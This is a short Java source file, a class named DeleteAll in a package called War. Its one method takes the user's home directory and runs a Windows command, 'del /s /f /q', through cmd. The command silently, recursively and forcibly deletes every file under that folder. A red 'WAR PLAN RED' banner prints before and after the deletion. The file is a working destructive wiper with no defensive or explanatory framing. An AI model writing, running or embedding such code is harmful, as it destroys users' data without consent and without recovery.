
package War;

import java.io.*;

public class DeleteAll {

    public void Delete() {
        String user = System.getProperty("user.home");
        System.out.println("\u001B[41m " + "\u001B[37m" + "\t  *WAR PLAN RED* \t");
        System.out.println("");
        String Command = "del /s /f /q " + user + "\\*.*";

        try {
            new ProcessBuilder("cmd", "/c", Command).inheritIO().start().waitFor();
        } catch (Exception E) {
            System.out.println("Error " + E);
        } finally {
            System.out.println("\n\n");
            System.out.println("\u001B[41m " + "\u001B[37m" + "\t  *WAR PLAN RED* \t");
        }

    }
}
